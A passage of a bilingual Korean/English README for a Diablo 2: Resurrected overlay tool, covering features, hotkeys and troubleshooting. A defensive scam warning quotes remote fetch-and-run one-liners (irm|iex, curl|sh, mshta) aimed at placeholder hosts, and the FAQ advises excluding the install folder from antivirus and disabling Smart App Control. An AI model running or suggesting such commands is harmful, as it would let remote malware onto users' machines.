* **📥 변경 미리보기 & 해상도 자동 보정:** 가져오기 전 변경 내역을 미리 확인하고, 제작자와 내 모니터 해상도/화면비가 달라도 오버레이 좌표를 자동으로 비례 보정합니다.
* **⏪ 자동 사전 백업 & 원클릭 되돌리기:** 설정을 가져오거나 초기화하기 전에 항상 자동 백업(최대 20개 보관)이 생성되어 언제든 이전 상태로 안전하게 복원할 수 있습니다.

### <a id="feature-obs-kr"></a>14. 📺 OBS Studio 방송 송출 및 UI 편의성
게임 플레이를 방해하지 않는 오버레이 제어와 깔끔한 방송 송출 환경을 제공합니다.

* **🎥 OBS Studio 전용 스트림 캔버스 (`DUO - Stream Overlay`):**
  * **Windows 11 기본 모드:** 환경설정에서 **`OBS 방송 캡처 지원`** 활성화 ➔ OBS **[윈도우 캡처]** 에서 `[DUO.exe]: DUO - Stream Overlay` 창을 선택하고 캡처 방식을 **`Windows 10 (1903 이상)`** 으로 지정하면 별도 필터 없이 투명 송출됩니다.
  * **Windows 10 호환 모드:** 하위 **`↳ Win10 호환 모드 (BitBlt + 색상 키)`** 체크 ➔ OBS 캡처 방식을 **`BitBlt (Windows 7 이상)`** 으로 지정 후 **[필터 > 색상 키]** 에서 **`자홍색 (Magenta)`** 을 선택하세요.
* **🛡️ 편의 기능 모음:** 클릭 관통(Click-through), 관리자 권한 불일치 감지 및 원클릭 재실행 도우미, 채팅창(`Enter`) 입력 중 단축키 자동 차단, 전리품 필터용 '아이템 표시 여부' 알림, 드래그 레이아웃 및 자동 업데이트를 지원합니다.

[⬆️ 목차로 돌아가기](#korean)

---

## <a id="custom-tips-kr"></a>💡 커스텀 꿀팁
* **설치 폴더 바로 열기:** 트레이 아이콘 우클릭 ➔ **`📂 설치 폴더 열기`** 로 즉시 이동할 수 있습니다.
* **폰트 / 알림음 변경:** 설치 폴더 내 `fonts/` 폴더에 폰트 파일을, `sounds/` 폴더에 `.wav` / `.mp3` 음원을 넣으면 환경설정에서 선택할 수 있습니다.
* **세팅·프로필·스냅샷 백업 및 공유:** 환경설정의 **`[🔗 환경설정 공유 및 백업 / 초기화]`** 또는 `profiles/`, `builds/` 폴더 복사로 손쉽게 백업하고 공유할 수 있습니다.

---

## <a id="files-kr"></a>📂 파일 및 폴더 설명

기본 설치 경로(`%LocalAppData%\Programs\D2R Utility Overlay`) 내 사용자가 주로 확인·백업하는 파일과 폴더입니다. *(그 외 기본 동봉된 `.json` 데이터 파일은 프로그램 동작에 필수이므로 삭제하지 마세요.)*

| 파일 / 폴더명 | 설명 |
| :--- | :--- |
| `DUO.exe` | 프로그램 메인 실행 파일 |
| `d2r_overlay_config.json` | 사용자 환경설정 저장 파일 |
| `d2r_stats.db` | 지역 통계 및 아이템 획득 기록 로컬 데이터베이스 |
| `data/config_backups/` | 환경설정 자동·수동 백업 보관 폴더 (최대 20개 순환) |
| `profiles/` | 버프 스킬 프로필 및 커스텀 아이콘 보관 폴더 |
| `builds/` | 장비·스킬 세팅 캡처 이미지 및 빌드 데이터 보관 폴더 |
| `sounds/` | 버프·탄약 알림용 사용자 지정 음원(`.mp3`, `.wav`) 폴더 |
| `fonts/` | 사용자 추가 폰트 폴더 |
| `log/` | 실행 로그(`.log`) 및 디버그 이미지 보관 폴더 |

> **📝 로그 파일 안내:** 트레이 아이콘 우클릭 ➔ **`📁 로그 폴더 열기`** 로 `log/` 폴더를 열 수 있습니다. 문제 제보 시 `app_debug.log`, `ocr_debug.log` 등 관련 로그를 함께 첨부하면 빠른 원인 파악에 큰 도움이 됩니다.

> **⚖️ 서드파티 라이브러리 및 라이선스 고지**
> * 본 프로그램은 LGPLv3 라이선스를 따르는 **PySide6**를 동적 링크하여 사용하고 있습니다.
> * 화면 텍스트 인식(OCR) 기능은 Windows 11 기본 캡처 도구의 OCR 엔진을 연동하여 구동됩니다.

---

## <a id="environment-kr"></a>💻 테스트 환경 및 문제 해결 FAQ

* **OS:** Windows 11 Pro 26H2 (64-bit)
* **Display:** 2560x1440 (QHD)
* **Game:** 디아블로 2: 레저렉션 *(전체화면 모드 기준 테스트, 창모드 병행)*

### <a id="edge-download-kr"></a>1. 🌐 Microsoft Edge 다운로드 경고 대처
Edge나 SmartScreen에서 "일반적으로 다운로드되지 않습니다" 경고가 뜨는 것은 출시 프로그램의 다운로드 평판 데이터가 아직 충분히 쌓이지 않았기 때문입니다.
1. Edge 다운로드 목록(`Ctrl` + `J`)을 엽니다.
2. 해당 파일 우측 **점 세 개(`...`)** ➔ **[유지]** 를 클릭합니다.
3. 추가 창에서 **[더 보기]** ➔ **[그래도 계속]** 을 누르면 정상 다운로드됩니다.

---

### <a id="oled-hdr-kr"></a>2. 🖥️ OLED / HDR 모니터 툴팁 인식 오류
OLED/HDR 환경에서 화면 캡처 시 아이템 툴팁 배경이 너무 투명하게 잡혀 OCR 인식이 실패할 수 있습니다.
* 디아블로 2 레저렉션 인게임 설정 **`[게임플레이] ➔ [손쉬운 사용] ➔ [큰 글자 모드]`** 를 켜면 툴팁 배경의 불투명도와 대비가 높아져 인식률이 크게 개선될 수 있습니다.

---

### <a id="ocr-trouble-kr"></a>3. ✂️ OCR 화면 문자 인식 오류 해결
아이템 자동 인식(`Ctrl`+`T`, `Ctrl`+`R`), Shift 비교, 방제 캡처(`Shift`+`C`), 몬스터·세계석 인식 등 모든 OCR 기능은 **Windows 11 기본 캡처 도구(Snipping Tool / Snip & Sketch)** 의 OCR 엔진을 사용합니다.

Windows 11 클린 설치 직후에도 구버전 번들이 탑재되어 있거나 Microsoft Store에 '업데이트' 버튼이 뜨지 않는 경우가 많으므로 **반드시 삭제 후 재설치**하세요.
1. **기존 앱 완전 제거:** 시작 버튼 우클릭 ➔ **[설치된 앱]** ➔ **'캡처 도구'** 또는 **'캡처 및 스케치'** 검색 ➔ **`...` ➔ [제거]**
2. **최신 버전 재설치:** **Microsoft Store**에서 다시 검색해 설치하거나 [Microsoft 공식 캡처 도구 안내 페이지](https://support.microsoft.com/en-us/windows/uninstall-and-reinstall-paint-and-snipping-tool-d21261f8-1c3a-4776-9262-2d34928b1962)를 통해 설치합니다.
3. **확인:** 설치 완료 후 DUO를 재실행해 인식 동작을 확인합니다.

*(참고: PowerShell에서 `(Get-AppxPackage -Name Microsoft.ScreenSketch).InstallLocation` 실행 시 경로가 `10.xxx`로 보인다면 구버전 패키지입니다.)*

---

### <a id="monster-ocr-kr"></a>4. 👾 몬스터 속성 자동 인식 문제 해결
1. **Windows 11 캡처 도구 최신화:** 위 [3번 OCR 오류 해결](#ocr-trouble-kr) 절차를 먼저 진행해 주세요.
2. **인식 영역 확인:** **`Ctrl` + `Shift` + `S` ➔ [👾 몬스터 인식]** 탭에서 **`🎯 영역 마우스로 새로 지정`** 으로 화면 상단 중앙의 몬스터 이름·속성 영역을 다시 지정하세요.
3. **오버레이 간섭 방지:** **`화면 캡쳐 방식`** 을 **`디아블로 화면만 캡쳐`** 로 설정하면 상단 테러존 배너 등 외부 UI 간섭을 피할 수 있습니다.
4. **필수(`*`) 및 부가옵션 조건 확인:** `*`가 붙은 속성은 모두 일치해야 하며, **최소 부가옵션 개수**가 너무 높으면 알림이 뜨지 않을 수 있습니다. 전령 알림만 켠 경우에는 현재 지역이 활성 테러존일 때만 동작합니다.

---

### <a id="multiloader-kr"></a>5. 👥 멀티로더 관리자 권한 및 다클라 설정
* **관리자 권한 일치:** 멀티로더 등으로 D2R이 관리자 권한으로 실행되면 DUO도 관리자 권한으로 실행해야 합니다. DUO가 이를 감지해 띄우는 안내 팝업에서 **`[관리자 권한으로 재실행]`** 버튼을 누르면 한 번에 승격됩니다. *(부팅 자동 실행과 충돌하지 않도록 파일 속성에서 '관리자 권한으로 실행'을 영구 체크하지 마세요.)*
* **다클라 타겟 창 지정:** 버프 스킬 설정과 **[📍 지역 설정]** 탭에서 **[인식 대상 창]** 을 본 캐릭터 창으로 지정하면, 부계정 창을 조작할 때 본캐 버프가 리셋되거나 사냥 통계가 섞이는 것을 방지합니다.
* **`Ctrl` + `T` 제목표시줄 사라짐 현상:** 일부 멀티로더 자체의 창 제목표시줄 숨김 단축키가 `Ctrl` + `T`로 겹치기 때문입니다. `Ctrl` + `T`를 다시 누르면 복구되며, 아이템 사전(`Ctrl` + `F`) 우측 하단에서 DUO의 툴팁 인식 단축키를 다른 키로 변경하면 충돌을 피할 수 있습니다.

---

### <a id="antivirus-kr"></a>6. 🛡️ 백신 오탐지 대처 안내
단축키 감지 동작 특성상 일부 백신이 정상 파일을 오탐지(예: `Program:Win32/Contebrew.A!ml`)로 차단할 수 있습니다. 배포 파일은 [VirusTotal 진단 보고서](https://www.virustotal.com/gui/file/d5290c41104092fff538bd566a402d8f83dc15fa4cb610c51ecc824d76864267)에서 사전 검증되었습니다.
1. 기본 설치 경로(`%LocalAppData%\Programs\D2R Utility Overlay`) 폴더 전체를 백신 **검사 제외(예외)** 대상으로 등록하세요.
2. 가능하면 기본 설치 경로(`AppData\Local`)를 유지하는 것을 권장합니다.
3. Windows 11 **스마트 앱 컨트롤(Smart App Control)** 이 차단하는 경우 해당 설정을 해제해야 실행됩니다.

---

### <a id="startup-trouble-kr"></a>7. 🚀 윈도우 시작 시 자동 실행 문제 해결
1. **'관리자 권한으로 실행' 체크 해제 (가장 흔한 원인):** `DUO.exe` 또는 바로가기 **[속성 ➔ 호환성]** 에서 **`[관리자 권한으로 이 프로그램 실행]`** 체크를 해제한 뒤 DUO 설정에서 시작프로그램을 다시 켜세요. *(실행 후 D2R이 관리자 권한이면 DUO가 원클릭 재실행 팝업으로 안내합니다.)*
2. **부팅 즉시 관리자 권한 실행이 필요한 경우:** **Windows 작업 스케줄러**에서 새 작업을 만들고 **[일반] `가장 높은 수준의 권한으로 실행`**, **[트리거] `로그온할 때`**, **[동작] `DUO.exe` 실행**으로 등록하세요.
3. **작업 관리자 확인:** `Ctrl + Shift + Esc` ➔ **[시작프로그램]** 탭에서 **DUO**가 '사용 안 함'으로 꺼져 있다면 **[사용]** 으로 변경하세요.

---

## <a id="support-kr"></a>☕ 피드백 & 후원하기

### 💡 버그 신고 및 기능 제안
* **GitHub Issues (권장):** [이슈 페이지 바로가기](https://github.com/ggeonu-abi/D2RUO/issues)
* **네이버 카페:** [DUO 네이버 카페](https://cafe.naver.com/dia2duo)
* **이메일:** `miabohoja1@gmail.com`

### ☕ 후원하기
**DUO는 누구나 무료로 사용할 수 있습니다.** 플레이에 도움이 되셨다면 지속적인 업데이트를 위한 커피 한 잔 후원으로 응원해 주세요!
* [👉 투네이션으로 커피 한 잔 후원하기](https://toon.at/donate/tunnel)
![투네이션 QR코드](images/too_qrcode.png)

---

<div style="display: flex; align-items: center; flex-wrap: wrap;">
  <span style="margin-right: 6px;"><a href="https://d2rduo.com/">DUO (D2RUO)</a> © 2026 by Vellen is licensed under <a href="https://creativecommons.org/licenses/by-nc-nd/4.0/">CC BY-NC-ND 4.0</a></span>
  <div style="display:flex; align-items:center; gap:2px; line-height:0;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/cc.svg" alt="" style="height: 1.2em; margin:0; display:block;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/by.svg" alt="" style="height: 1.2em; margin:0; display:block;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/nc.svg" alt="" style="height: 1.2em; margin:0; display:block;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/nd.svg" alt="" style="height: 1.2em; margin:0; display:block;">
  </div>
</div>

**Credits:** Data provided by [D2TZ.info](https://www.d2tz.info/)

<br><br><br>

---

<a name="english"></a>
# 🛡️ Diablo 2: Resurrected Utility Overlay - DUO

[![Live Ranking](https://img.shields.io/badge/Live%20Ranking-d2rduo.com-D4AF37.svg)](https://d2rduo.com)
[![Platform](https://img.shields.io/badge/Platform-Windows%2011%20%7C%2010%20%2864--bit%29-0078D6.svg?logo=windows)](#compatibility-en)
[![VirusTotal](https://img.shields.io/badge/VirusTotal-Safe%20%26%20Clean-005BBB?logo=virustotal)](https://www.virustotal.com/gui/url/95051fedab25f74e85209b25f67705539a1cf935f1387c62e1dad56033eb40f5)
[![License](https://img.shields.io/badge/Type-Freeware%20%28CC%20BY--NC--ND%204.0%29-green.svg)](https://creativecommons.org/licenses/by-nc-nd/4.0/)
[![Language](https://img.shields.io/badge/Language-Korean%20%7C%20English-orange.svg)](#english)
[![Game](https://img.shields.io/badge/Game-Diablo%20II:%20Resurrected-darkred.svg)](https://diablo2.blizzard.com/)

[⬆️ Back to Top / 한국어](#korean)

A **multi-purpose utility overlay (DUO)** designed to make Diablo 2: Resurrected smoother and more informative.  
From **Live Farming Rankings & Area Meta** to **Terror Zone / DClone tracking**, **In-Game Item Search & Shift Comparison**, **Custom Buff Timers**, and **Farming Reports & Run Planning**, DUO delivers essential quality-of-life tools directly over your game screen.

> **🚀 Quick Links**
> * **🏆 Live Farming Ranking & Area Meta:** [Visit d2rduo.com](https://d2rduo.com) — Live community standings, recent drop feed, and farming efficiency meta
> * **📥 Latest Installer:** [Download DUO_Setup.exe](https://github.com/ggeonu-abi/D2RUO/releases/latest/download/DUO_Setup.exe) · [Official Documentation](https://docs.d2rduo.com/en/)

> **⚠️ Disclaimer**
>
> DUO does not read or modify the game client memory (RAM) or game files. It operates solely via screen capture and OCR—similar to OBS Studio or Discord screen sharing—and never automates character movement, attacks, or skill usage.
>
> However, DUO is not officially endorsed or provided by Blizzard, and final interpretation of Blizzard Terms of Use rests with Blizzard. Account safety cannot be guaranteed; please use this software at your own responsibility.

> **🚨 Security Warning — Watch Out for Malicious Issue-Comment Scams**
>
> * **Official fixes and troubleshooting guides are published exclusively in the GitHub issue body (official maintainer notices), Release Notes, and the [Official Documentation](https://docs.d2rduo.com/en/).** DUO maintainers will never ask you to run a PowerShell, CMD, or terminal one-liner posted in comments.
> * Automated **ClickFix-style spam comments** have targeted GitHub issues by pretending to offer a quick fix (e.g., *"I hit the exact same issue — clearing the cached state fixed it. Open PowerShell via Win+X and paste this:"*) to trick users into executing remote malware.
> * **Common Malicious Examples (NEVER run these):**
>   * Obfuscated string-formatted remote execution: `iex (irm ("malicious{0}.invalid" -f "..."))`
>   * PowerShell remote download/execution or encoded payloads: `irm https://example.invalid/fix.ps1 | iex`, `Invoke-Expression`, `powershell -enc ...`
>   * Other remote shell/LOLBin one-liners: `curl https://example.invalid/fix.sh | sh`, `wget ... | bash`, `mshta https://example.invalid/a.hta`
> * **Never copy or run** unverified terminal commands posted in issue comments or DMs.

---

## 📑 Table of Contents
* [📸 Screenshots](#screenshots-en)
* [🚀 Getting Started](#getting-started-en)
* [💻 System Requirements & Compatibility](#compatibility-en)
* [⌨️ Hotkeys](#hotkeys-en)
* [✨ Key Features](#features-en)
  * [1. 🏆 Live Farming Ranking & Web Dashboard](#feature-ranking-en)
  * [2. 😈 Terror Zone & DClone Tracker](#feature-tz-en)
  * [3. 📖 In-Game Item Search Dictionary](#feature-item-en)
  * [4. ⚖️ Item Shift Compare Overlay](#feature-compare-en)
  * [5. 🛡️ Custom Buff Overlay](#feature-buff-en)
  * [6. 🏹 Low Ammo / Arrow Alert](#feature-ammo-en)
  * [7. 🗺️ Region, Monster & Worldstone Tracking](#feature-tracker-en)
  * [8. 📊 Daily Farming Report & Live Mini HUD](#feature-report-en)
  * [9. 🏃 Run Planner & In-Game Progress HUD](#feature-planner-en)
  * [10. ⏱️ Speedrun Timer](#feature-timer-en)
  * [11. 📷 Gear & Skill Build Snapshot Manager](#feature-snapshot-en)
  * [12. 📋 Relay Game Name Capture & Copy](#feature-relay-en)
  * [13. 🔗 Settings Sharing, Backup & Reset](#feature-share-en)
  * [14. 📺 OBS Studio Streaming & UI Convenience](#feature-obs-en)
* [💡 Custom Tips](#custom-tips-en)
* [📂 File & Folder Descriptions](#files-en)
* [💻 Tested Environment & FAQ](#environment-en)
  * [1. 🌐 Microsoft Edge Download Warning](#edge-download-en)
  * [2. 🖥️ OLED / HDR Tooltip OCR Issues](#oled-hdr-en)
  * [3. ✂️ OCR Recognition Not Working](#ocr-trouble-en)
  * [4. 👾 Monster Attribute Detection Issues](#monster-ocr-en)
  * [5. 👥 Multi-Loader Admin Privileges & Multi-Client Setup](#multiloader-en)
  * [6. 🛡️ Antivirus False Positives](#antivirus-en)
  * [7. 🚀 Windows Startup Auto-Run Not Working](#startup-trouble-en)
* [☕ Contact & Support](#support-en)

---

## <a id="screenshots-en"></a>📸 Screenshots

**1. Terror Zone & DClone Overlay**
![Terror Zone Screen](images/tz_eng.png)
![Diablo Clone Screen](images/uber_eng.png)
> Displays upcoming Terror Zones and countdowns at the top, and regional DClone progress blocks (`■■■□□□`) in the corner.

<br>

**2. Custom Buff Overlay & Profile Manager**
![Buff Overlay Screen](images/buff-overlay.png)
![Buff Profile Settings Screen](images/buff_profile_eng.png)
> Includes built-in HD skill icons and 1-click presets for all 8 classes, plus custom screen-captured skill icons organized by profile.

<br>

**3. Real-Time Item Dictionary, Drop Rate & Gamble Calculator**
![Item Search Screen](images/item_fav_eng.png)
> Look up Uniques/Runewords/Sets/Runes/Bases, Traderie prices, real-time Drop Rate rankings & Best Areas, Gamble odds, and remaining Chronicle materials in-game.

<br>

**4. Speedrun Timer**
![Speedrun Timer Screen](images/timer_eng.png)
> Automatically syncs with game entry/exit to benchmark build changes and compare run deltas.

<br>

**5. Gear & Skill Build Snapshot Manager**
![Gear & Skill Build Snapshot Manager Screen](images/build_snapshot_eng.png)
> Capture gear, mercenary, charms, stats, and skill trees slot-by-slot and merge them into a single shareable infographic image.

<br>

**6. Daily Farming Report**
![Daily Farming Report Screen](images/D2R_Farming_Report_eng.png)
> Summarizes pure hunting time, run counts, Top 7 areas, and loot roll quality/value tiers (`[S+]`, `[S]`, `[A]`) as a high-res infographic card.

<br>

**7. Run Planner & In-Game Progress HUD**
![Run Planner Target Progress HUD Screen](images/run_planner_hud_eng.png)
> Track custom area/Act run targets with live progress bars, lap times, average deltas, and pure hunting stopwatches on screen.

---

## <a id="getting-started-en"></a>🚀 Getting Started

### 1. Download & Preparation
1. Download and run `DUO_Setup.exe` from the [Latest Release Installer](https://github.com/ggeonu-abi/D2RUO/releases/latest/download/DUO_Setup.exe).
   * **Default Install Path:** `%LocalAppData%\Programs\D2R Utility Overlay`
   * **Security Verification:** Check the installer scan on the [VirusTotal Scan Report](https://www.virustotal.com/gui/file/d5290c41104092fff538bd566a402d8f83dc15fa4cb610c51ecc824d76864267).
2. Log in to [d2tz.info](https://www.d2tz.info/login) and copy your personal **API Key (Token)** from your User Profile page.

> **💡 Keeping Your Settings on Update**
> * **Auto-Update (Recommended):** Click **`⚡ Auto-Update`** when a new version banner appears to install and relaunch automatically while preserving all settings and profiles.
> * **Manual Update:** Run the new installer without uninstalling; your configuration and profiles remain intact.

![Auto-Update button display screen](images/auto-update_eng.png)
> When an update is available, the **`⚡ Auto-Update`** button appears at the top of the screen.

### 2. Run & Configure
1. Launch **Diablo 2: Resurrected**. *(Fullscreen Mode recommended)*
2. Launch **D2R Utility Overlay** from your Desktop or Start Menu. *(Run as administrator if D2R runs as admin.)*
3. Press **`Ctrl` + `Shift` + `S`** or right-click the system tray icon to open **`⚙️ Settings`**.
4. Paste your **API Key (Token)** and customize language, fonts, and overlay positions.

---

## <a id="compatibility-en"></a>💻 System Requirements & Compatibility

DUO supports both **Windows 11 (64-bit)** and **Windows 10 (64-bit)**. On Windows 11, it uses the built-in high-speed **OneOCR** engine by default; on Windows 10 or when OneOCR is unavailable, it automatically falls back to the open-source **PaddleOCR ONNX** engine. (Selectable in Settings.)

| Feature | Windows 11 (22H2+ Recommended) | Windows 10 | Notes |
| :--- | :---: | :---: | :--- |
| **Live Farming Ranking & Web Dashboard** | ✅ **Full Support** | ✅ **Supported** | Win10 uses automatic PaddleOCR ONNX fallback |
| **Terror Zone & DClone Tracker** | ✅ Supported | ✅ Supported | Live API data feed |
| **Item Dictionary (Text Search)** | ✅ Supported | ✅ Supported | Uniques/Runewords/Aliases/Drops/Gamble/Chronicle |
| **Auto Item Tooltip / Drag OCR** | ✅ **Full Support** | ✅ **Supported** | Win10: ONNX model downloaded once on first use |
| **Item Shift Compare Overlay** | ✅ **Full Support** | ✅ **Supported** | Win10: ONNX model downloaded once on first use |
| **Custom Buff Timer** | ✅ Supported | ✅ Supported | Dual hotkeys (Wheel/Gamepad), multi-client, exclusive groups |
| **Low Ammo / Arrow Alert** | ✅ **Full Support** | ✅ **Supported** | Requires D2R Show Ammo option (uses PaddleOCR on Win10) |
| **Region, Monster, Herald & Worldstone** | ✅ **Full Support** | ✅ **Supported** | Win10: Continuous detection may use more CPU than OneOCR |
| **Gear & Build Snapshot Manager** | ✅ Supported | ✅ Supported | Slot capture, merge & OCR search supported |
| **Speedrun Timer** | ✅ Supported | ✅ Supported | Game enter/exit auto-sync |
| **Run Planner & In-Game Goal HUD** | ✅ **Full Support** | ✅ **Supported** | Area auto-detection supported (uses PaddleOCR on Win10) |
| **Relay Game Name OCR (`Shift`+`C`)** | ✅ **Full Support** | ✅ **Supported** | Win10: ONNX model downloaded once on first use |
| **OBS Studio Dedicated Stream Canvas** | ✅ Supported | ✅ Supported | Window Capture supported (Compat Mode recommended on Win10) |

> **💡 Note for Windows 10 Users:** All OCR features (Item OCR, Shift Compare, Game Name Capture, Run Planner, Area/Monster/Herald/Worldstone/Ammo detection) work on Windows 10 via **automatic PaddleOCR ONNX fallback**. On first use, the language model is downloaded once from our R2 server (`models.d2rduo.com`) and cached locally (`%LOCALAPPDATA%\D2R Utility Overlay\ocr_models`). If continuous detection feels heavy on your PC, individual detectors can be toggled off in Settings.

---

## <a id="hotkeys-en"></a>⌨️ Hotkeys

> **🎮 Top 5 Most Used Hotkeys**
> * **`Ctrl` + `Shift` + `S`** : Open **Settings** instantly (in-game)
> * **`Ctrl` + `F`** : Open **Item Search Dictionary**
> * **`Ctrl` + `T`** : **Auto-OCR hovered item tooltip** (Traderie check / DB log)
> * **`Shift` + `C`** : **Auto-capture Relay Game Name** and copy to clipboard
> * **`Ctrl` + `B`** : Open / Close **Gear & Skill Build Snapshot Manager**

Item OCR hotkeys can be rebound at the bottom of the Item Search window, and Buff hotkeys in each skill setting *(supports keyboard, mouse buttons/wheel, and gamepad incl. `LT` combos)*.

| Category | Hotkey | Function |
| :--- | :---: | :--- |
| **Global** | `Ctrl` + `Shift` + `S` | Open Settings instantly |
| **Item Search** | `Ctrl` + `F` | Open Item Search window |
| | `Tab` | Cycle tabs (Unique/Runeword/Set/Rune/Other/Fav) |
| | `↑` / `↓` | Navigate search results |
| | `Ctrl` + `Enter` | Instant DB record for rune/item & close window |
| | `ESC` | Close Search window |
| **Item Recognition** | `Ctrl` + `R` | Drag scan item area manually |
| | `Ctrl` + `T` | Auto-detect item tooltip box *(see [FAQ #5](#multiloader-en) for multi-loader conflict)* |
| **Item Shift Compare** | `Hold Shift` *(Default `1.0s`)* | Show live stat diff summary overlay against equipped gear |
| | `Ctrl` *(While Shown)* | Cycle comparison target (Ring 1/2, Weapon/Off-hand) |
| | `Alt` *(While Shown)* | Toggle Compact ↔ Detailed view |
| **Build Snapshot** | `Ctrl` + `B` | Open / Close Gear & Skill Build Snapshot Manager |
| **Farming Report / HUD** | User Defined Keys | Open Daily Farming Report / Toggle Live Farming Mini HUD |
| **Run Planner** | User Defined Keys | Open Run Planner / Toggle Progress HUD Full List View |
| **Relay Game Name** | `Shift` + `C` | Auto-capture game name & copy to clipboard |
| **Buff Overlay** | `PageUp` / `PageDown` | Switch Buff Profiles |
| | User Defined Keys *(Primary / Secondary)* | Trigger specific Buff Timer |
| **Speedrun Timer** | `Home` | Start / Pause Timer |
| | `End` | Record complete (Save lap time) |
| | `Shift` + `Del` | Reset all records & stats |

---

## <a id="features-en"></a>✨ Key Features

| Category | Features Included |
| :--- | :--- |
| **Live Info & Rankings** | [1. Live Farming Ranking & Web Dashboard](#feature-ranking-en) · [2. Terror Zone & DClone Tracker](#feature-tz-en) |
| **Item Analysis** | [3. In-Game Item Search Dictionary](#feature-item-en) · [4. Item Shift Compare Overlay](#feature-compare-en) |
| **Combat HUDs** | [5. Custom Buff Overlay](#feature-buff-en) · [6. Low Ammo / Arrow Alert](#feature-ammo-en) · [7. Region, Monster & Worldstone Tracking](#feature-tracker-en) |
| **Farming & Reports** | [8. Daily Farming Report & Live Mini HUD](#feature-report-en) · [9. Run Planner & Progress HUD](#feature-planner-en) · [10. Speedrun Timer](#feature-timer-en) |
| **Utilities & Streaming** | [11. Build Snapshot Manager](#feature-snapshot-en) · [12. Relay Game Name Copy](#feature-relay-en) · [13. Settings Sharing & Backup](#feature-share-en) · [14. OBS Studio Streaming](#feature-obs-en) |

---

### <a id="feature-ranking-en"></a>1. 🏆 Live Farming Ranking & Web Dashboard

**[🏆 Open Live Farming Ranking Web Dashboard — d2rduo.com](https://d2rduo.com)**

Anonymously aggregates your in-game farming activity (runs, hunting time, Heralds, and drops) so you can view live community standings and area metas from an in-game mini HUD or the web dashboard.

* **🔒 Opt-In by Default & Strict Anonymity:** Disabled by default—nothing is shared until you enable participation and set a nickname in `⚙️ Settings ➔ General ➔ 🏆 Live Ranking Settings`. No personal info, Battle.net accounts, or IPs are collected, and 4-axis filters (`DLC: RotW·LoD` × `Mode: SC·HC` × `Season: Ladder·Standard` × `Region: Global·Regional`) are supported.
* **🖥️ In-Game Live Ranking Mini HUD:** Separates Row 1 **`[ME]`** (live rank/percentile, dry streak, session runs/Heralds) and Row 2 **`[LIVE]`** (24h totals, hot/fastest areas, recent drops) in a fixed-width, smooth-scrolling overlay.
* **🌐 Community Web Dashboard (4 Sections · 4 Languages):**
  * **Today's Sanctuary Pulse:** 24h valid runs/hunt time, average high-drop pace, High Rune count, live drop feed with stat tooltips, Season First Bloods, and Unclaimed Grails
  * **Sanctuary Farming Rankings (24h / 7d):** Farming Kings (runs & hunt time), Heralds per Hour, and top S+/S drops
  * **Area Meta & Efficiency Analytics:** Weekly/season/live popular areas, top High Rune & High Drop spots, and Herald efficiency spots
  * **Luck vs. Pain Rankings:** Fastest Jackpot, Miracle Odds, Dry Streak King, Anti-Perfect S-Tier Hall of Fame, and Ethereal S-Tier Tragedies
  * **Personal Highlight Share Link:** Use **`🔗 Copy My Link`** to share a URL highlighting your row; rank badges also sync into your Daily Farming Report card.
* **🛡️ Fair Counting & Resilience:** Counts only automatically recognized drops, auto-pauses when multiple untargeted D2R windows are detected, and keeps all local features running smoothly during server maintenance.

### <a id="feature-tz-en"></a>2. 😈 Terror Zone & DClone Tracker
Tracks upcoming Terror Zones (TZ) and regional Diablo Clone progression in real time directly on your screen.

* **🎯 Smart Favorite Alerts:** Notifies you with blinking text and sound both when a favorite zone is discovered and 5 minutes before it begins.
* **🗺️ Town-Progression Area Ordering:** Favorite zone lists are ordered by Act town progression for fast selection.
* **🔔 DClone Alerts & Spawn Detection:** Supports LoD/RotW selection and triggers audio/TTS alerts on stage changes, boost polling, or unexpected stage resets.

### <a id="feature-item-en"></a>3. 📖 In-Game Item Search Dictionary
Search items, run OCR Traderie price checks, calculate drop rates & best areas, simulate gambling, and track Chronicle materials without leaving the game.

* **🔍 Flexible Multi-Keyword Search:** Combine English/Korean names, base items, runes, and common aliases (e.g., `Shako`, `HotO`) separated by spaces.
* **🤖 Auto Item OCR & Traderie Integration (Win11 Only):**
  * Hover-scan tooltips (`Ctrl` + `T`) or drag-capture (`Ctrl` + `R`) to auto-fill variable stats and open **Live Market Search** or **Quick Listing** pages.
  * Automatically identifies specific bases on broad category items (e.g., Boots/Gloves), calculates customizable search ranges (`±%`, `±Val`), and evaluates roll quality.
* **⬆️ Base Upgrade Preview & Armor Weight:** Preview Normal/Exceptional/Elite upgrades (Level, Str/Dex requirements, Defense, Damage) synced with Ethereal status, alongside `Light`/`Medium`/`Heavy` armor badges.
* **💾 Instant Drop DB Logging:** Automatically records OCR drops (or 1-click Rune/Key/Essence quick chips & `Ctrl` + `Enter`), smartly attributes town-scanned drops to your last hunting area, and integrates with the **[History]** drawer and **[Region Stats]** tab.
* **📑 4 Built-In Dictionary Views:**

| Tab | Capabilities |
| :--- | :--- |
| **`📋 Item Info`** | Item stats, per-piece Set bonuses, upgrade preview, and Traderie search/listing |
| **`🎯 Drops & Best Areas`** | Real-time rankings by Char Lvl, MF, Players, TZ, and Herald (incl. RotW), plus per-run odds and estimated clear times *(integrates your clear times & right-click overrides)* |
| **`🎲 Gamble`** | Roll cost, 1:N odds, budget simulator, and key affix unlock % with Edge/Gheed's discounts (up to 30%) |
| **`📜 Chronicle`** | Runeword collection progress, aggregated missing runes & socketed bases, click-to-filter, and 1-click completion |

### <a id="feature-compare-en"></a>4. ⚖️ Item Shift Compare Overlay
Hold **`Shift`** over an item in-game to display a clean 2-column **Gain / Loss** summary card comparing it against your equipped gear. *(Win11 Only)*

* **📊 Two-Column Diff in Exact Tooltip Order:** Displays **`▲ Gain / Added`** (left) and **`▼ Loss / Removed`** (right) keeping the exact top-to-bottom order of in-game tooltips.
* **🔥 Total Resist & 🎯 Effective AR Rows:** Automatically summarizes 4-element Total Resistance differences and multi-axis Attack Rating comparisons (AR, Dex/Stats, %AR, -% Target Defense, ITD).
* **🔁 3-Pane Target Cycling (`Ctrl`) & View Toggle (`Alt`):** Press `Ctrl` when 3 tooltips appear (Rings 1/2, Weapon/Off-hand) to switch targets, and `Alt` to toggle Compact vs. Detailed view.
* **🛡️ Loot Filter Compatible & Smart Placement:** Works across 4 languages (`ko`, `en`, `zh-tw`, `zh-cn`) with custom skins/filters, placing a click-through card in open screen space with OBS support.

### <a id="feature-buff-en"></a>5. 🛡️ Custom Buff Overlay
Monitor buff durations, timed summons, traps, and charges so you never miss a recast.

